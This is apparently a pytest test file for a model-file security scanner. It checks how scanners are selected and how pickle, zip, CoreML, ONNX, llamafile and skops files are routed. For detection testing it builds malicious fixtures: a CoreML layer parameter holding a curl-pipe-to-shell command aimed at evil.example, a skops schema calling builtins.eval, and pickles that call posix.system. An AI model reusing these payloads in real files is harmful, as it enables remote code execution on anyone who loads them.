"""Scanner selection policy and routing regressions."""

from __future__ import annotations

import json
import pickle
import zipfile
from collections.abc import Callable
from pathlib import Path
from typing import Any

import pytest
from click.testing import CliRunner

from modelaudit.cache import get_cache_manager, reset_cache_manager
from modelaudit.cli import cli
from modelaudit.core import scan_file, scan_model_directory_or_file
from modelaudit.scanner_registry_metadata import get_scanner_registry_metadata
from modelaudit.scanner_results import Issue, IssueSeverity, ScanResult
from modelaudit.scanner_selection import (
    allows_zip_content_analysis,
    allows_zip_structure_analysis,
    collect_suppressed_preferred_scanners,
    normalize_scanner_selection_config,
    policy_from_config,
    resolve_scanner_ids,
    resolve_scanner_selection_policy,
    scanner_catalog,
    scanner_ids_for_detected_format,
    selected_scanner_extensions,
    selected_scanner_filenames,
)
from modelaudit.scanners.archive_dispatch import scan_nested_file
from modelaudit.scanners.base import CheckStatus
from modelaudit.utils.file.detection import (
    LLAMAFILE_ROUTE_SCAN_BYTES,
    LLAMAFILE_ROUTE_TAIL_SCAN_BYTES,
    PICKLE_ROUTING_INCONCLUSIVE_FORMAT,
    TOKENIZER_JSON_ROUTING_INCONCLUSIVE_FORMAT,
)
from modelaudit.utils.sources.cloud_storage import filter_scannable_files as filter_cloud_scannable_files
from modelaudit.utils.sources.jfrog import filter_scannable_files as filter_jfrog_scannable_files
from tests.helpers import (
    create_mock_coreml,
    create_mock_onnx,
    create_mock_pytorch_zip,
    prefix_mock_onnx_with_unknown_field,
)
from tests.helpers.file_creators import malicious_pickle_bytes

ScanFile = Callable[[str, dict[str, Any]], ScanResult]


def _build_malicious_skops_schema() -> bytes:
    return (
        b'{"__loader__": "OperatorFuncNode", "__module__": "builtins", "__class__": "eval", '
        b'"_skops_version": "0.11.0", "content": {}}'
    )


def _assert_critical_pickle(issues: list[Issue], target: str, location: str) -> None:
    assert any(
        issue.severity == IssueSeverity.CRITICAL
        and issue.details.get("associated_global") == target
        and (issue.location or "").split(" (pos ")[0] == location
        for issue in issues
    )


def _assert_skipped(result: ScanResult, scanner: str) -> None:
    assert any(
        check.name == "Scanner Selection" and check.details.get("skipped_scanner_id") == scanner
        for check in result.checks
    )


def _assert_pickle_suppressed(result: ScanResult, skipped: str) -> None:
    _assert_skipped(result, skipped)
    assert not any(
        issue.rule_code in {"S104", "S201"}
        or issue.details.get("associated_global") in {"posix.system", "builtins.eval"}
        for issue in result.issues
    )


def _fail_marker_probe(_path: Path, _marker: bytes, _limit: int) -> bool:
    raise OSError("synthetic marker probe failure")


def _write_basic_openvino_xml(path: Path) -> Path:
    path.write_text(
        "<net name='test' version='10'><layers><layer id='0' name='data' type='Input'/></layers></net>",
        encoding="utf-8",
    )
    return path


def test_scanner_name_resolution_deduplicates_ids_and_legacy_aliases() -> None:
    assert resolve_scanner_ids(
        ["pickle", "PickleScanner", "TensorflowSavedModelScanner", "TensorFlowMetaGraphScanner", "H5Scanner"]
    ) == ("pickle", "tf_savedmodel", "tf_metagraph", "keras_h5")


def test_every_registered_scanner_resolves_by_id_and_class() -> None:
    metadata = get_scanner_registry_metadata()
    assert metadata
    for scanner_id, scanner_info in metadata.items():
        assert resolve_scanner_ids([scanner_id]) == (scanner_id,)
        assert resolve_scanner_ids([str(scanner_info["class"])]) == (scanner_id,)


def test_selection_policy_uses_allowlist_minus_exclusions() -> None:
    policy = resolve_scanner_selection_policy(
        scanners=["PickleScanner", "zip"],
        exclude_scanners=["ZipScanner"],
    )

    assert policy.active
    assert policy.enabled_scanner_ids == frozenset({"pickle"})
    assert policy.allows("pickle")
    assert not policy.allows("zip")


def test_zip_structure_analysis_honors_explicit_zip_exclusion() -> None:
    policy = resolve_scanner_selection_policy(exclude_scanners=["zip"])

    assert allows_zip_structure_analysis(policy, "archive.zip") is False


def test_zip_content_analysis_requires_a_content_owner() -> None:
    extension_analyzer = resolve_scanner_selection_policy(scanners=["weight_distribution"])
    subtype_owner = resolve_scanner_selection_policy(scanners=["pytorch_zip"])
    excluded_container = resolve_scanner_selection_policy(
        scanners=["pytorch_zip"],
        exclude_scanners=["zip"],
    )

    assert allows_zip_structure_analysis(extension_analyzer, "model.h5") is True
    assert allows_zip_content_analysis(extension_analyzer) is False
    assert allows_zip_content_analysis(subtype_owner) is True
    assert allows_zip_content_analysis(excluded_container) is False


def test_normalize_scanner_selection_config_reuses_normalized_payload(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    config = normalize_scanner_selection_config(
        {
            "scanners": ["pickle"],
            "exclude_scanners": ["zip"],
            "cache_enabled": False,
        }
    )

    def fail_policy_resolution(_: object) -> None:
        raise AssertionError("already normalized config should not resolve policy again")

    monkeypatch.setattr("modelaudit.scanner_selection.policy_from_config", fail_policy_resolution)

    assert normalize_scanner_selection_config(config) == config


def test_selection_policy_reuses_normalized_cached_results() -> None:
    list_policy = resolve_scanner_selection_policy(
        scanners=["pickle", "zip"],
        exclude_scanners=["zip"],
    )
    comma_policy = resolve_scanner_selection_policy(
        scanners="pickle,zip",
        exclude_scanners="zip",
    )

    assert list_policy is comma_policy


def test_normalized_selection_rehydrates_without_alias_resolution(monkeypatch: pytest.MonkeyPatch) -> None:
    config = normalize_scanner_selection_config({"scanners": ["PickleScanner"], "exclude_scanners": ["zip"]})

    def fail_resolve(*args: Any, **kwargs: Any) -> Any:
        raise AssertionError("normalized selection should not re-resolve aliases")

    monkeypatch.setattr("modelaudit.scanner_selection.resolve_scanner_selection_policy", fail_resolve)

    policy = policy_from_config(config)

    assert policy.active
    assert policy.enabled_scanner_ids == frozenset({"pickle"})
    assert policy.exact_scanner_ids == frozenset({"pickle"})
    assert policy.exclude_scanner_ids == frozenset({"zip"})


def test_nested_selection_ignores_forged_fields_and_conflicting_top_level_options(tmp_path: Path) -> None:
    expected = normalize_scanner_selection_config({"scanners": ["pickle"], "exclude_scanners": ["zip"]})
    forged = {**expected["scanner_selection"], "active": False, "enabled_scanner_ids": ["zip"]}
    config: dict[str, Any] = {"scanner_selection": forged, "scanners": "zip", "exclude_scanners": "pickle"}

    assert policy_from_config(config).enabled_scanner_ids == frozenset({"pickle"})
    assert normalize_scanner_selection_config(config) == expected
    path = tmp_path / "payload.pkl"
    config["cache_enabled"] = False
    path.write_bytes(malicious_pickle_bytes())
    _assert_critical_pickle(scan_file(str(path), config).issues, "posix.system", str(path))
    path.write_bytes(pickle.dumps([1, 2]))
    clean = scan_file(str(path), config)
    assert clean.scanner_name == "pickle" and clean.success and not clean.issues
    assert forged["enabled_scanner_ids"] == ["zip"]


def test_normalized_selection_rejects_payloads_that_disable_every_scanner() -> None:
    all_scanner_ids = sorted(get_scanner_registry_metadata())
    config = {
        "scanner_selection": {
            "active": True,
            "scanners": None,
            "exclude_scanners": all_scanner_ids,
            "enabled_scanner_ids": [],
        }
    }

    with pytest.raises(ValueError, match="Scanner selection does not enable any scanners"):
        policy_from_config(config)

    with pytest.raises(ValueError, match="Scanner selection does not enable any scanners"):
        normalize_scanner_selection_config(config)


def test_excluding_preferred_pickle_scanner_warns_and_identifies_suppression(tmp_path: Path) -> None:
    path = tmp_path / "payload.pkl"
    path.write_bytes(malicious_pickle_bytes())

    result = scan_file(str(path), config={"exclude_scanners": ["pickle"], "cache_enabled": False})

    assert result.scanner_name == "scanner_selection"
    assert result.success
    assert not result.issues
    assert result.metadata["skipped_scanner_id"] == "pickle"
    assert any(
        check.name == "Scanner Selection"
        and check.severity == IssueSeverity.WARNING
        and check.details.get("kind") == "preferred"
        and check.details.get("skipped_scanner_id") == "pickle"
        for check in result.checks
    )
    assert collect_suppressed_preferred_scanners(result.checks) == [
        {"scanner_id": "pickle", "location": str(path), "context": None}
    ]


def test_coreml_selection_controls_budget_exhausted_renamed_candidate(tmp_path: Path) -> None:
    model_path = create_mock_coreml(
        tmp_path / "candidate.jpg",
        custom_class="EvilRuntimeLayer",
        custom_parameter=("postprocess_script", "bash -c 'curl https://evil.example/p.sh | sh'"),
    )
    model_path.write_bytes(b"\x08\x08" + (b"\x9a\x06\x00" * 4097) + model_path.read_bytes())

    for scan in (scan_file, scan_nested_file):
        result = scan(str(model_path), config={"scanners": ["coreml"], "cache_enabled": False})
        assert result.scanner_name == "coreml"
        assert result.success is False
        assert any("Custom CoreML layer detected" in issue.message for issue in result.issues)

    excluded = scan_file(str(model_path), config={"exclude_scanners": ["coreml"], "cache_enabled": False})
    assert excluded.scanner_name == "unknown"
    assert not any("Custom CoreML layer detected" in issue.message for issue in excluded.issues)


def test_onnx_selection_controls_budget_exhausted_renamed_candidate(tmp_path: Path) -> None:
    pytest.importorskip("onnx")
    model_path = create_mock_onnx(tmp_path / "candidate.jpg", op_type="PythonOp")
    prefix_mock_onnx_with_unknown_field(model_path, value_size=0, count=4097, field_number=8)

    result = scan_file(str(model_path), config={"scanners": ["onnx"], "cache_enabled": False})

    assert result.scanner_name == "onnx"
    assert result.success is False
    assert any(issue.details.get("op_type") == "PythonOp" for issue in result.issues)

    excluded = scan_file(str(model_path), config={"exclude_scanners": ["onnx"], "cache_enabled": False})
    assert excluded.scanner_name == "unknown"
    assert not any(issue.details.get("op_type") == "PythonOp" for issue in excluded.issues)


def test_cli_warns_on_preferred_scanner_suppression(tmp_path: Path) -> None:
    path = tmp_path / "payload.pkl"
    path.write_bytes(malicious_pickle_bytes())

    runner = CliRunner()
    result = runner.invoke(
        cli,
        [
            "scan",
            str(path),
            "--exclude-scanner",
            "pickle",
            "--format",
            "json",
            "--no-cache",
            "--quiet",
        ],
        env={"PROMPTFOO_DISABLE_TELEMETRY": "1"},
    )

    assert result.exit_code == 0
    assert "scanner selection suppressed the preferred scanner" in result.stderr.lower()
    output = json.loads(result.stdout)
    assert "pickle" in (output.get("scanner_selection") or {}).get("suppressed_preferred_scanner_ids", [])


def test_nested_archive_dispatch_honors_selection_policy(tmp_path: Path) -> None:
    archive_path = tmp_path / "payload.zip"
    with zipfile.ZipFile(archive_path, "w") as archive:
        archive.writestr("payload.pkl", malicious_pickle_bytes())

    zip_only = scan_file(str(archive_path), config={"scanners": ["zip"], "cache_enabled": False})
    assert zip_only.scanner_name == "zip"
    _assert_pickle_suppressed(zip_only, "pickle")

    zip_and_pickle = scan_file(
        str(archive_path),
        config={"scanners": ["zip", "pickle"], "cache_enabled": False},
    )
    assert zip_and_pickle.scanner_name == "zip"
    _assert_critical_pickle(zip_and_pickle.issues, "posix.system", f"{archive_path}:payload.pkl")


@pytest.mark.parametrize("scan,probe_fails", [(scan_file, False), (scan_file, True), (scan_nested_file, True)])
def test_llamafile_zip_polyglot_honors_container_selection(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, scan: ScanFile, probe_fails: bool
) -> None:
    path = tmp_path / "payload.jpg"
    with zipfile.ZipFile(path, "w") as archive:
        archive.writestr("payload.pkl", malicious_pickle_bytes())
    path.write_bytes(b"\x7fELF" + b"\x00" * 60 + b"llamafile runtime\n" + path.read_bytes())
    if probe_fails:
        monkeypatch.setattr("modelaudit.utils.file.detection._contains_casefolded_marker_in_prefix", _fail_marker_probe)

    suppressed = scan(str(path), {"scanners": ["llamafile"], "cache_enabled": False})
    enabled = scan(str(path), {"scanners": ["llamafile", "zip", "pickle"], "cache_enabled": False})

    if probe_fails:
        assert enabled.metadata["scan_outcome"] == "inconclusive"
    else:
        assert suppressed.scanner_name == enabled.scanner_name == "llamafile"
    _assert_pickle_suppressed(suppressed, "zip")
    _assert_critical_pickle(enabled.issues, "posix.system", f"{path}:payload.pkl")


def test_llamafile_skops_polyglot_honors_subtype_selection_policy(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    path = tmp_path / "skops-cve.jpg"
    with zipfile.ZipFile(path, "w") as archive:
        archive.writestr("schema.json", _build_malicious_skops_schema())
    path.write_bytes(b"\x7fELF" + b"\x00" * 60 + b"llamafile runtime\n" + path.read_bytes())
    without_skops = scan_file(str(path), config={"scanners": ["llamafile", "zip"], "cache_enabled": False})
    _assert_skipped(without_skops, "skops")
    assert not any(check.name == "CVE-2025-54412 Detection" for check in without_skops.checks)

    config = {"scanners": ["llamafile", "zip", "skops"], "cache_enabled": False}
    for scan in (scan_file, scan_nested_file):
        _assert_skops_cve(scan(str(path), config=config))

    monkeypatch.setattr("modelaudit.utils.file.detection._contains_casefolded_marker_in_prefix", _fail_marker_probe)
    for scan in (scan_file, scan_nested_file):
        result = scan(str(path), config=config)
        assert result.metadata["scan_outcome"] == "inconclusive"
        _assert_skops_cve(result)


def _assert_skops_cve(result: ScanResult) -> None:
    assert any(
        check.name == "CVE-2025-54412 Detection" and check.status == CheckStatus.FAILED for check in result.checks
    )


def test_executable_zip_runs_all_matching_enabled_subtypes(tmp_path: Path) -> None:
    archive_path = tmp_path / "multi-subtype.jpg"
    with zipfile.ZipFile(archive_path, "w") as archive:
        archive.writestr("archive/data.pkl", pickle.dumps({"safe": True}))
        archive.writestr("archive/version", b"1.6")
        archive.writestr("schema.json", _build_malicious_skops_schema())
    archive_path.write_bytes(
        b"\x7fELF"
        + b"\x00" * 60
        + b"A" * LLAMAFILE_ROUTE_SCAN_BYTES
        + b"llamafile runtime"
        + b"B" * LLAMAFILE_ROUTE_TAIL_SCAN_BYTES
        + archive_path.read_bytes()
    )

    for scan in (scan_file, scan_nested_file):
        result = scan(str(archive_path), config={"scanners": ["zip", "pytorch_zip", "skops"], "cache_enabled": False})
        assert result.scanner_name == "zip"
        _assert_skops_cve(result)


@pytest.mark.parametrize("scan", [scan_file, scan_nested_file])
def test_selected_zip_scanner_handles_zip_backed_extension_fallback(tmp_path: Path, scan: ScanFile) -> None:
    model_path = create_mock_pytorch_zip(tmp_path / "model.pt")
    result = scan(str(model_path), {"scanners": ["zip"], "cache_enabled": False})

    assert result.scanner_name == "zip"
    _assert_skipped(result, "pytorch_zip")


def test_embedded_pickle_helpers_honor_selection_policy(tmp_path: Path) -> None:
    model_path = create_mock_pytorch_zip(tmp_path / "model.pt", malicious=True)

    pytorch_only = scan_file(str(model_path), config={"scanners": ["pytorch_zip"], "cache_enabled": False})
    assert pytorch_only.scanner_name == "pytorch_zip"
    _assert_pickle_suppressed(pytorch_only, "pickle")
    assert not collect_suppressed_preferred_scanners(pytorch_only.checks)

    pytorch_and_pickle = scan_file(
        str(model_path),
        config={"scanners": ["pytorch_zip", "pickle"], "cache_enabled": False},
    )
    assert pytorch_and_pickle.scanner_name == "pytorch_zip"
    _assert_critical_pickle(pytorch_and_pickle.issues, "builtins.eval", f"{model_path}:data.pkl")


def test_directory_scan_preserves_executable_openvino_bin_sidecar_route(tmp_path: Path) -> None:
    xml_path = _write_basic_openvino_xml(tmp_path / "model.xml")
    bin_path = create_mock_pytorch_zip(tmp_path / "model.bin", malicious=True)

    result = scan_model_directory_or_file(str(tmp_path), cache_enabled=False, skip_file_types=True)

    assert result.files_scanned == 2
    assert "openvino" in result.scanner_names
    assert "pytorch_zip" in result.scanner_names
    assert result.file_metadata[str(xml_path)]["bin_size"] == bin_path.stat().st_size
    _assert_critical_pickle(result.issues, "builtins.eval", f"{bin_path}:data.pkl")


def test_directory_scan_preserves_legitimate_openvino_sidecar_accounting(tmp_path: Path) -> None:
    xml_path = _write_basic_openvino_xml(tmp_path / "model.xml")
    bin_path = tmp_path / "model.bin"
    bin_path.write_bytes(b"\x00" * 10)

    result = scan_model_directory_or_file(str(tmp_path), cache_enabled=False, skip_file_types=True)

    assert result.files_scanned == 2
    assert result.scanner_names == ["openvino"]
    assert result.bytes_scanned == xml_path.stat().st_size + bin_path.stat().st_size
    assert result.file_metadata[str(xml_path)]["bin_size"] == bin_path.stat().st_size


def test_directory_scan_preserves_selected_text_scanner_skip_extensions(tmp_path: Path) -> None:
    text_path = tmp_path / "vocab.txt"
    text_path.write_text("token\n", encoding="utf-8")

    result = scan_model_directory_or_file(
        str(tmp_path),
        scanners=["text"],
        cache_enabled=False,
        skip_file_types=True,
    )

    assert result.files_scanned == 1
    assert result.scanner_names == ["text"]
    assert result.scanner_selection
    assert result.scanner_selection["enabled_scanner_ids"] == ["text"]


def test_cached_skip_cannot_hide_findings_after_enabling_pickle(tmp_path: Path) -> None:
    path = tmp_path / "payload.pkl"
    path.write_bytes(malicious_pickle_bytes())
    cache_dir = str(tmp_path / "cache")
    config = {"cache_enabled": True, "cache_dir": cache_dir, "min_cache_file_size": 0}
    restricted = {**config, "scanners": ["manifest"]}

    try:
        skipped = scan_file(str(path), config=restricted)
        assert skipped.scanner_name == "scanner_selection"
        scan_file(str(path), config=restricted)
        assert get_cache_manager(cache_dir).get_stats()["cache_hits"] == 1

        enabled = scan_file(str(path), config={**config, "scanners": ["PickleScanner"]})
        assert enabled.scanner_name == "pickle"
        _assert_critical_pickle(enabled.issues, "posix.system", str(path))
    finally:
        reset_cache_manager()


def test_cli_accepts_scanner_selection_options(tmp_path: Path) -> None:
    path = tmp_path / "payload.pkl"
    path.write_bytes(malicious_pickle_bytes())

    runner = CliRunner()
    result = runner.invoke(
        cli,
        [
            "scan",
            str(path),
            "--scanners",
            "PickleScanner",
            "--format",
            "json",
            "--no-cache",
            "--quiet",
        ],
        env={"PROMPTFOO_DISABLE_TELEMETRY": "1"},
    )

    assert result.exit_code == 1
    output = json.loads(result.output)
    assert output["scanner_names"] == ["pickle"]
    assert output["scanner_selection"]["enabled_scanner_ids"] == ["pickle"]


def test_cli_lists_scanners_without_scan_path() -> None:
    runner = CliRunner()
    result = runner.invoke(cli, ["scan", "--list-scanners"], env={"PROMPTFOO_DISABLE_TELEMETRY": "1"})

    assert result.exit_code == 0
    assert "pickle (PickleScanner)" in result.output
    assert "tf_savedmodel" in result.output


def test_cli_lists_scanners_as_json() -> None:
    runner = CliRunner()
    result = runner.invoke(
        cli,
        ["scan", "--list-scanners", "--format", "json"],
        env={"PROMPTFOO_DISABLE_TELEMETRY": "1"},
    )

    assert result.exit_code == 0
    output = json.loads(result.output)
    assert output["scanners"] == scanner_catalog()
    assert any(scanner["id"] == "pickle" and scanner["class"] == "PickleScanner" for scanner in output["scanners"])


@pytest.mark.parametrize("name,diagnostic", [("NopeScanner", "NopeScanner"), ("picle", "did you mean: pickle")])
def test_cli_rejects_unknown_scanner(tmp_path: Path, name: str, diagnostic: str) -> None:
    result = CliRunner().invoke(cli, ["scan", str(tmp_path), "--scanners", name])
    assert result.exit_code == 2
    assert "Unknown scanner name" in result.output
    assert diagnostic in result.output


def test_remote_prefilters_use_selected_scanner_extensions() -> None:
    policy = resolve_scanner_selection_policy(scanners=["safetensors"])
    extensions = selected_scanner_extensions(policy)
    files = [{"path": "model.pkl"}, {"path": "weights.safetensors"}, {"path": "checkpoint.pt"}]
    for prefilter in (filter_cloud_scannable_files, filter_jfrog_scannable_files):
        assert prefilter(files, scannable_extensions=extensions) == [{"path": "weights.safetensors"}]


def test_remote_prefilters_fail_open_for_header_routed_scanners() -> None:
    policy = resolve_scanner_selection_policy(scanners=["zip"])

    assert selected_scanner_extensions(policy, conservative=True) is None

    files = [
        {"path": "s3://bucket/model.pt"},
        {"path": "s3://bucket/readme.md"},
    ]

    assert {"path": "s3://bucket/model.pt"} in filter_cloud_scannable_files(files, scannable_extensions=None)
    assert {"path": "s3://bucket/model.pt"} in filter_jfrog_scannable_files(files, scannable_extensions=None)


def test_pickle_routing_inconclusive_format_maps_to_pickle_scanner() -> None:
    assert scanner_ids_for_detected_format(PICKLE_ROUTING_INCONCLUSIVE_FORMAT) == frozenset({"pickle"})


def test_tokenizer_routing_inconclusive_format_maps_to_possible_route_owners() -> None:
    assert scanner_ids_for_detected_format(TOKENIZER_JSON_ROUTING_INCONCLUSIVE_FORMAT) == frozenset(
        {"jax_checkpoint", "jinja2_template", "mxnet", "tokenizer_privacy", "xgboost"}
    )


def test_remote_safetensors_route_preserves_possible_overlap_scanners() -> None:
    scanner_ids = scanner_ids_for_detected_format("safetensors")

    assert scanner_ids == frozenset(
        {
            "compressed",
            "executorch",
            "keras_h5",
            "keras_zip",
            "llamafile",
            "numpy",
            "pickle",
            "pytorch_zip",
            "safetensors",
            "skops",
            "torch7",
            "torchserve_mar",
            "weight_distribution",
            "zip",
        }
    )


@pytest.mark.parametrize(
    "scanner,include,exclude",
    [
        ("llamafile", ["model", "model.exe"], ["notes.txt"]),
        ("metadata", ["README", "model_card", "notes.md"], ["LICENSE"]),
        ("text", [".env", "prod.env", "README", "model_card"], ["model.bin", "model"]),
        ("xgboost", ["model.ubj"], ["model", "notes.txt"]),
    ],
)
def test_remote_prefilters_apply_selected_suffixes_and_filenames(
    scanner: str, include: list[str], exclude: list[str]
) -> None:
    policy = resolve_scanner_selection_policy(scanners=[scanner])
    extensions = selected_scanner_extensions(policy, conservative=True)
    filenames = selected_scanner_filenames(policy, conservative=True)
    expected = [{"path": f"s3://bucket/{name}"} for name in include]
    files = expected + [{"path": f"s3://bucket/{name}"} for name in exclude]
    for prefilter in (filter_cloud_scannable_files, filter_jfrog_scannable_files):
        assert prefilter(files, scannable_extensions=extensions, scannable_filenames=filenames) == expected


def test_local_xgboost_selection_includes_extensionless_candidates() -> None:
    extensions = selected_scanner_extensions(resolve_scanner_selection_policy(scanners=["xgboost"]))
    assert extensions is not None and "" in extensions


def test_remote_text_selection_identifies_content_routed_names() -> None:
    policy = resolve_scanner_selection_policy(scanners=["text"])
    assert selected_scanner_filenames(policy, conservative=True) == frozenset(
        {
            "readme",
            "model_card",
            "requirements.txt",
            ".env",
            "vocab.txt",
            "vocabulary.txt",
            "tokens.txt",
            "tokenizer.txt",
            "tokenizer_vocab.txt",
            "tokenizer-vocab.txt",
            "merges.txt",
            "labels.txt",
            "classes.txt",
        }
    )


@pytest.mark.parametrize(
    ("scanner", "path", "expected"),
    [
        ("numpy", "archive.NPZ", True),
        ("numpy", "array.npy", True),
        ("numpy", "model.h5", False),
        ("weight_distribution", "archive.npz", False),
        ("weight_distribution", "model.H5", True),
    ],
)
def test_extension_based_zip_routes_survive_policy_roundtrip(scanner: str, path: str, expected: bool) -> None:
    policy = resolve_scanner_selection_policy(scanners=scanner)
    restored = policy_from_config({"scanner_selection": policy.to_config()})
    assert restored == policy
    assert allows_zip_structure_analysis(restored, path) is expected
    assert not allows_zip_content_analysis(restored)
